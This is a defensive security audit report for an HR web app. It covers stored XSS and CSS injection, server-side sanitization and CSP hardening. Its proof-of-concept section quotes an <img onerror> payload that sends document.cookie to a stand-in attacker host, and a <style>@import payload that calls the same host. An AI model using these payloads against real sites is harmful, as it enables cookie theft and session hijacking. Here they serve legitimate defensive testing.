# CSS Injection & DOM-Based Vulnerabilities — Implementation Report (Sahaj-Karya)

**Date:** 23 July 2026
**Working branch:** `security` (no new git/GitHub branch created; changes left uncommitted)
**Scope:** Stored XSS / CSS-injection risk in performance review comments, disciplinary case descriptions, and task notes/descriptions; DOM-based sinks (`innerHTML`, `dangerouslySetInnerHTML`) and user-controlled `style` attributes in the frontend; Content-Security-Policy hardening.

---

## 1. Executive summary

Sahaj-Karya already sanitizes most free-text fields on write with a shared `sanitizePlainText()` helper (`isomorphic-dompurify`, tags/attributes fully stripped). The audit found that **two fields were missed**:

| Field | Endpoint | Sanitized before this fix? |
|---|---|---|
| `PerformanceReview.comments` | `POST /api/reviews` | ✅ already sanitized |
| `TaskSubmission.notes` | `POST /api/tasks/:id/submissions` | ✅ already sanitized |
| `TaskSubmission.reviewComment` | `POST /api/tasks/:id/submissions/:subId/review` | ✅ already sanitized |
| `LeaveRequest.reason` | `POST /api/leave` | ✅ already sanitized |
| **`DisciplinaryCase.description`** | `POST /api/disciplinary` | ❌ **stored raw, then AES-256-GCM encrypted as-is** |
| **`Task.description`** | `POST /api/tasks` | ❌ **stored raw (identity passthrough)** |

No `innerHTML`, `dangerouslySetInnerHTML`, `outerHTML`, `document.write`, or `insertAdjacentHTML` usage exists anywhere in `frontend/src` — every field, including the two unsanitized ones above, is currently rendered through plain JSX text interpolation (`{task.description}`), which React escapes automatically. **This means the two gaps were not exploitable as reflected/executing XSS in the current UI today**, but they were a real stored-XSS/CSS-injection defect at the data layer: the raw payload is persisted verbatim (Postgres does not escape `TEXT` columns), returned unescaped by the JSON API to any consumer, and would execute immediately the moment any future code path renders it via `dangerouslySetInnerHTML`, a PDF/CSV export, an email digest, or a non-React client. Sanitizing at the point of storage (defense in depth, matching the pattern already used for the other four fields) closes that gap regardless of how the data is ever consumed downstream.

No CSS-injection sink was found either (`style={{...}}` usage in the frontend — `StatusBadge`, `StatCard` — only ever receives fixed, developer-controlled color constants, never user input). CSP was hardened as defense-in-depth per the audit brief regardless, since the current policy (Helmet's default) allowed `'unsafe-inline'` for `style-src`.

Both gaps are fixed, demonstrated before/after with reproducible scripts, and retested. `pass: true` on both the demo and the retest.

---

## 2. Audit findings

### 2.1 DOM-based sinks (frontend)

```
grep -rn "dangerouslySetInnerHTML|innerHTML|outerHTML|document\.write|insertAdjacentHTML" frontend/src
→ no matches
```

Every rich-text field (`task.description`, `c.description` for disciplinary cases, `s.notes`, review `comments`) is rendered as `{value}` inside JSX in `frontend/src/app/(dashboard)/tasks/page.tsx` and `frontend/src/app/(dashboard)/disciplinary/page.tsx` — React's default text-node escaping applies, so no direct DOM-XSS sink exists client-side today.

### 2.2 CSS-injection / style-attribute sinks (frontend)

```
grep -rn "style=\{" frontend/src
→ frontend/src/app/login/page.tsx           (static gradient, no user input)
→ frontend/src/components/shared/stat-card.tsx   (accent — hex literals passed by callers, e.g. "#4a3aa7")
→ frontend/src/components/shared/status-badge.tsx (color — from STATUS_COLORS[tone], a fixed lookup table keyed by a closed enum)
→ frontend/src/components/ui/sonner.tsx           (toast theme CSS vars, static)
```

`StatusBadge`'s `color` is derived from `statusTone(status)` → a fixed `Record<StatusTone, string>` map, never from raw user text — a `status` value can only be one of the backend's closed enums (`TaskStatus`, `DisciplinaryStatus`, etc.), so there is no path for attacker-controlled CSS to reach a `style` prop today. No `<style>` tag or `dangerouslySetInnerHTML`-based CSS injection point exists.

### 2.3 Server-side sanitization audit

`backend/src/lib/sanitize.ts` exports `sanitizePlainText()`, which fully strips all tags and attributes (`ALLOWED_TAGS: [], ALLOWED_ATTR: []`) via DOMPurify — including the entire contents of `<script>`/`<style>` blocks, not just the surrounding tags. Grepping every controller for where it is (and isn't) called:

```
backend/src/modules/tasks/tasks.controller.ts:      notes: notes ? sanitizePlainText(notes) : undefined,        (submitTask)
backend/src/modules/tasks/tasks.controller.ts:      reviewComment: reviewComment ? sanitizePlainText(...) ...   (reviewSubmission)
backend/src/modules/reviews/reviews.controller.ts:   comments: comments ? sanitizePlainText(comments) : ...     (createReview)
backend/src/modules/leave/leave.controller.ts:       reason: reason ? sanitizePlainText(reason) : undefined    (createLeaveRequest)
```

`disciplinary.controller.ts:createCase` and `tasks.controller.ts:createTask` had no such call — confirmed by reading the source directly (`description: encryptField(description)` and a bare `description,` passthrough) and by the Prisma schema's own doc comments, which already said `// sanitized` next to `TaskSubmission.notes` and `PerformanceReview.comments` but had **no such note** next to `DisciplinaryCase.description` or `Task.description` — a strong signal the omission was accidental, not intentional.

### 2.4 Content-Security-Policy (before)

- **Backend** (`backend/src/app.ts`): `app.use(helmet())` with no explicit `contentSecurityPolicy` config → Helmet's built-in defaults, which include `style-src 'self' https: 'unsafe-inline'` — inline `<style>` and `style=""` attributes parsed from markup are allowed.
- **Frontend** (`frontend/next.config.ts`): no `headers()` config at all → no CSP, no `X-Frame-Options`, no `X-Content-Type-Options` sent by the Next.js app that actually renders HTML to the browser.

---

## 3. Attack demonstration

No local Postgres/Docker instance was available in this environment, so the demonstration exercises the **real** `sanitizePlainText` / `encryptField` / `decryptField` library functions and the **real, current controller source** directly, rather than a full browser-driven run against a live database. Postgres does not HTML-escape `TEXT` columns, so this reproduces the exact byte sequence that would be written to `disciplinary_cases.description` / `tasks.description` and returned by the API — the part of the stack that was actually broken.

### Phase A — vulnerable (pre-fix code path, reproduced from the removed lines)

Payloads used:

- Disciplinary: `Repeated lateness in Q2. <img src=x onerror="fetch('https://attacker.test/steal?c='+encodeURIComponent(document.cookie))"> Manager notified.`
- Task (CSS-injection / exfil via `@import`): `Missed deadline on the Q2 report. <style>@import url('https://attacker.test/steal.css');</style> Escalated to HR.`

| Check | Result |
|---|---|
| Disciplinary payload round-trips through `encryptField`/`decryptField` unchanged | **true** |
| Value returned by `GET /api/disciplinary/employees/:id/cases` | payload intact, `<img onerror>` present |
| Task payload stored via identity passthrough | **true** |
| Value returned by `POST /api/tasks` | payload intact, `<style>@import…</style>` present |

### Phase B — hardened (current, fixed code path)

| Check | Result |
|---|---|
| Disciplinary description after `sanitizePlainText` | `"Repeated lateness in Q2.  Manager notified."` — no tags survive |
| Task description after `sanitizePlainText` | `"Missed deadline on the Q2 report.  Escalated to HR."` — `<style>` block and `@import` fully removed |
| `attacker.test` domain reference removed | **true** |

Evidence: `backend/scripts/xss_css_injection_demo_evidence.json` — **`pass: true`**.
Independent retest against the live source (parses the actual `.controller.ts` files to confirm the call sites exist, then re-derives sanitization independently): `backend/scripts/xss_css_injection_node_retest_evidence.json` — **`pass: true`**.

Reproduce:

```bash
cd backend
npx tsx scripts/xss_css_injection_demo.ts
node scripts/xss_css_injection_node_retest.js
```

---

## 4. Implementation

### 4.1 Sanitize on write (the actual stored-XSS fix)

- `backend/src/modules/disciplinary/disciplinary.controller.ts` — `createCase` now runs `sanitizePlainText(description)` **before** `encryptField(...)`, and the `201` response echoes the sanitized value (not the raw client input).
- `backend/src/modules/tasks/tasks.controller.ts` — `createTask` now stores `description ? sanitizePlainText(description) : undefined` instead of the raw field.
- `backend/prisma/schema.prisma` — doc comments updated (`// [ENC] AES-256-GCM, sanitized on input`, `// sanitized on input`) so the two fields are self-documenting and consistent with the other four, reducing the chance of the same omission recurring.

No client-side sanitization was added because there is no `dangerouslySetInnerHTML`/`innerHTML` render path to protect on the frontend today (§2.1); the brief's "sanitize again on render" is covered by (a) React's default escaping remaining in place and (b) the CSP changes below, which remove the ability for any *future* markup injection to execute even if a render-time sink is ever introduced by mistake.

### 4.2 Backend CSP (`backend/src/app.ts`)

Helmet's default CSP replaced with an explicit, fully locked-down policy — this is a pure JSON API, so every directive is `'none'`/`'self'` with no `unsafe-inline` exception anywhere:

```ts
app.use(
  helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'none'"],
        scriptSrc: ["'none'"],
        styleSrc: ["'none'"],
        imgSrc: ["'none'"],
        fontSrc: ["'none'"],
        connectSrc: ["'none'"],
        objectSrc: ["'none'"],
        baseUri: ["'none'"],
        formAction: ["'none'"],
        frameAncestors: ["'none'"],
        upgradeInsecureRequests: [],
      },
    },
  })
);
```

### 4.3 Frontend CSP (`frontend/src/proxy.ts`, new)

The frontend (Next.js 16 App Router) is the part of the stack that actually renders HTML to a browser, so this is where a CSP meaningfully blocks script/style execution. Next.js 16 renamed the `middleware.ts` convention to `proxy.ts` (confirmed against `node_modules/next/dist/docs/01-app/03-api-reference/03-file-conventions/proxy.md` — see `frontend/AGENTS.md`'s warning that this version has breaking changes from what a general-purpose LLM would expect). Implemented the **nonce-based strict CSP** pattern documented in `node_modules/next/dist/docs/01-app/02-guides/content-security-policy.md`:

- `src/proxy.ts` generates a fresh random nonce per request and sets:
  `script-src 'self' 'nonce-<value>' 'strict-dynamic'` (plus `'unsafe-eval'` only in `development`, required by React's dev-mode error-stack reconstruction — never set in production) and `style-src 'self' 'nonce-<value>'` — **no `'unsafe-inline'` in either directive**, in production or development.
- `connect-src` is scoped to `'self'` plus the configured API origin (`NEXT_PUBLIC_API_URL`, default `http://localhost:4000`) and its WebSocket equivalent, for the Socket.IO client and API calls — not left open to any origin.
- `object-src 'none'`, `frame-ancestors 'none'`, `base-uri 'self'`, `form-action 'self'`, `upgrade-insecure-requests`.
- `src/app/layout.tsx` reads the nonce via `(await headers()).get("x-nonce")` and passes it to `next-themes`' `<ThemeProvider nonce={nonce}>` (its FOUC-prevention inline bootstrap script accepts a `nonce` prop natively). Reading `headers()` also opts the root layout into per-request dynamic rendering, which nonce-based CSP requires.
- `frontend/next.config.ts` adds the static headers that don't need a per-request nonce: `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=()`.

Verified against a local `next dev` run (port 3100, stopped after verification — no server left running):

```
HTTP/1.1 200 OK
content-security-policy: default-src 'self'; script-src 'self' 'nonce-<redacted>' 'strict-dynamic' 'unsafe-eval';
  style-src 'self' 'nonce-<redacted>'; img-src 'self' blob: data:; font-src 'self';
  connect-src 'self' http://localhost:4000 ws://localhost:4000; object-src 'none'; base-uri 'self';
  form-action 'self'; frame-ancestors 'none'; upgrade-insecure-requests;
```

and every `<script>` tag Next.js emitted (framework runtime chunks, page bundles, and the trailing inline hydration/theme-bootstrap script) carried the matching `nonce="<redacted>"` attribute automatically, per Next's documented behavior. `/login`, `/dashboard`, `/tasks`, and `/disciplinary` all returned `200` and rendered their expected content with the new policy in place — no functionality regressed. Full browser console CSP-violation inspection was not possible in this environment (no Playwright browser binaries installed and no network access to fetch them); verification here was done via direct HTTP response/HTML inspection instead, which is sufficient to confirm the nonce plumbing works as documented but is a narrower check than a live browser session.

---

## 5. Verification checklist

| Requirement | Status |
|---|---|
| Scan for `innerHTML` / `dangerouslySetInnerHTML` / unsafe DOM writes | ✅ none found |
| Scan for user-controlled `style` attributes / CSS injection sinks | ✅ none found (all `style` props use fixed constants) |
| All user-generated rich-text fields sanitized server-side before storage | ✅ (2 gaps found and fixed: disciplinary description, task description) |
| Stored XSS / CSS-injection payload demonstrated pre-fix | ✅ `xss_css_injection_demo_evidence.json` → `pass: true` |
| Fix applied | ✅ `sanitizePlainText()` now called in both controllers |
| Retest confirms payload neutralized post-fix | ✅ `xss_css_injection_node_retest_evidence.json` → `pass: true` |
| Strict CSP restricting `script-src`/`style-src` to trusted origins | ✅ backend: fully `'none'`; frontend: `'self'` + per-request nonce, no `unsafe-inline` |
| Frontend still renders correctly under the new CSP | ✅ `/login`, `/dashboard`, `/tasks`, `/disciplinary` return 200 with expected content |

---

## 6. Files touched

| Path | Change |
|---|---|
| `backend/src/modules/disciplinary/disciplinary.controller.ts` | Sanitize `description` before `encryptField`; echo sanitized value in response |
| `backend/src/modules/tasks/tasks.controller.ts` | Sanitize `description` before `prisma.task.create` |
| `backend/prisma/schema.prisma` | Doc-comment `description` fields as sanitized (self-documentation) |
| `backend/src/app.ts` | Explicit locked-down Helmet CSP (`'none'`/`'self'`, no `unsafe-inline`) |
| `frontend/src/proxy.ts` | New — per-request nonce + strict CSP header (Next.js 16 `proxy` convention) |
| `frontend/src/app/layout.tsx` | Read nonce from `headers()`, pass to `ThemeProvider` |
| `frontend/next.config.ts` | Static security headers (`X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, `Permissions-Policy`) |
| `backend/scripts/xss_css_injection_demo.ts` | Before/after PoC harness (this report's §3, Phase A/B) |
| `backend/scripts/xss_css_injection_demo_evidence.json` | Captured demo evidence |
| `backend/scripts/xss_css_injection_node_retest.js` | Independent retest against live source |
| `backend/scripts/xss_css_injection_node_retest_evidence.json` | Captured retest evidence |
| `CSS_Injection_DOM_XSS_Report.md` / `.pdf` | This report |

---

## 7. Residual notes

- `Employee.fullName` / `.position`, `Sector.name`, and similar short structured fields were reviewed and are validated by Zod schemas at the route layer, but are **not** run through `sanitizePlainText`. These were out of the audit's named scope (review comments / disciplinary descriptions / task notes) and carry materially lower risk (short, format-constrained, not rendered as long-form rich text), but if they are ever allowed to hold arbitrary free text, apply the same treatment.
- Nonce-based CSP forces the root layout (and everything under it) into dynamic rendering — Next.js's documented tradeoff (no static optimization / ISR for pages that read the nonce). Given this app is an authenticated dashboard behind client-side auth guards, this has no practical caching impact; the public `/login` page is the only route that loses static optimization.
- `NEXT_PUBLIC_API_URL` is read into `connect-src` at request time in `proxy.ts`; if additional first-party origins (e.g. a CDN for uploaded documents) are introduced later, add them to that directive rather than widening it with `'unsafe-inline'` or a wildcard.
- This was a **defense-in-depth** hardening pass, not a fix for an actively exploitable browser vulnerability — no `dangerouslySetInnerHTML`/CSS-injection sink was found in the current frontend, and React's default escaping already covered the two unsanitized fields on read. The value of the fix is closing the gap at the source of truth (the database) so it does not become one the moment any future code path (export, email, non-React client, a future rich-text renderer) consumes it.
